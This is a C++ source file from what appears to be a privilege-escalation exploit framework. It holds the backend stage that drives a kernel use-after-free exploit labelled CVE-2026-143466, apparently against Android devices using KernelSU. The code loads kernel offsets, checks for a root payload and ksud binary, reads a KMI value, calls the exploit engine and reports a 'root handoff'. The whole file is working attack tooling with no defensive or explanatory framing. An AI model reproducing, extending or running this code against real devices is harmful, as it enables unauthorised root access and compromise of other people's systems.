#include "session/backend/cve_2026_143466_backend.hpp"

#include "session/backend/cve_2026_143466/engine_params.h"
#include "support/logging.h"

#include <cstdio>
#include <cstring>
#include <string>
#include <unistd.h>

namespace lsprivilege::session::backend {
    namespace {
        bool valid_uar_config(const lspriv_uar143466_config &cfg) noexcept {
            const uint64_t *values = reinterpret_cast<const uint64_t *>(&cfg);
            const size_t count = sizeof(cfg) / sizeof(uint64_t);
            for (size_t i = 0; i < count; i++) {
                if (values[i] == 0) return false;
            }
            return true;
        }

        bool load_kmi_file(const std::string &path, char *out, size_t cap) {
            if (cap == 0) return false;
            FILE *file = std::fopen(path.c_str(), "rb");
            if (!file) return false;
            char buf[128] = {};
            const size_t got = std::fread(buf, 1, sizeof(buf) - 1, file);
            std::fclose(file);
            size_t len = got;
            while (len > 0 && (buf[len - 1] == '\n' || buf[len - 1] == '\r' ||
                               buf[len - 1] == ' ' || buf[len - 1] == '\t')) {
                len--;
            }
            if (len == 0 || len >= cap) return false;
            for (size_t i = 0; i < len; i++) {
                const char c = buf[i];
                const bool valid = (c >= '0' && c <= '9') || (c >= 'a' && c <= 'z') ||
                                   (c >= 'A' && c <= 'Z') || c == '_' || c == '-';
                if (!valid) return false;
            }
            std::memcpy(out, buf, len);
            out[len] = '\0';
            return true;
        }
    } // namespace

    template <class Middleware>
        requires std::same_as<Middleware, route::Cve2026_143466Policy>
    StageResult Cve2026_143466Policy::run(ExploitSession &session,
                                          const profile::kernel_offsets &decoded,
                                          const char *debug_dir, bool force_attack,
                                          VictimChain &chain) {
        (void) debug_dir;
        (void) force_attack;
        (void) chain;
        if (!valid_uar_config(decoded.uar143466)) {
            pr_warning("uar143466: incomplete kernel configuration in profile\n");
            return StageResult::CleanSkip;
        }
        lspriv_uar143466_engine_state *state = lspriv_uar143466_state();
        if (!state) return StageResult::Failed;
        std::memset(state, 0, sizeof(*state));
        const std::string dir = session.runtime.home_dir + "/uar143466";
        const std::string payload = dir + "/root_payload";
        const std::string marker = dir + "/ROOTED_FLAG";
        const std::string ksud = dir + "/ksud";
        const std::string kmi_file = dir + "/ksu_kmi";
        std::snprintf(state->payload_path, sizeof(state->payload_path), "%s",
                      payload.c_str());
        std::snprintf(state->marker_path, sizeof(state->marker_path), "%s",
                      marker.c_str());
        std::snprintf(state->ksud_path, sizeof(state->ksud_path), "%s",
                      ksud.c_str());
        if (::access(state->payload_path, X_OK) != 0) {
            pr_warning("uar143466: root_payload is missing at %s\n",
                     state->payload_path);
            return StageResult::CleanSkip;
        }
        if (::access(state->ksud_path, X_OK) != 0) {
            pr_warning("uar143466: ksud is missing at %s\n", state->ksud_path);
            return StageResult::CleanSkip;
        }
        if (!load_kmi_file(kmi_file, state->ksu_kmi, sizeof(state->ksu_kmi))) {
            pr_warning("uar143466: invalid or missing ksud KMI file at %s\n",
                       kmi_file.c_str());
            return StageResult::CleanSkip;
        }
        pr_info("uar143466: using ksud KMI %s\n", state->ksu_kmi);
        pr_info("uar143466: starting exploit with dynamically loaded profile\n");
        const int32_t rc = lspriv_uar143466_run();
        if (rc == 0) {
            pr_success("uar143466: root handoff complete\n");
            return StageResult::Done;
        }
        pr_warning("uar143466: exploit failed rc=%d\n", rc);
        return StageResult::Failed;
    }

    template StageResult Cve2026_143466Policy::run<route::Cve2026_143466Policy>(
            ExploitSession &, const profile::kernel_offsets &, const char *, bool,
            VictimChain &);
} // namespace lsprivilege::session::backend

extern "C" const lspriv_uar143466_config *lspriv_uar143466_cfg(void) {
    const auto &session = lsprivilege::session::g_exploit_session;
    if (!session.active_offsets) return nullptr;
    return &session.active_offsets->uar143466;
}

extern "C" lspriv_uar143466_engine_state *lspriv_uar143466_state(void) {
    return &lsprivilege::session::g_exploit_session.uar143466_state;
}

extern "C" const char *lspriv_uar143466_payload_path(void) {
    return lsprivilege::session::g_exploit_session.uar143466_state.payload_path;
}
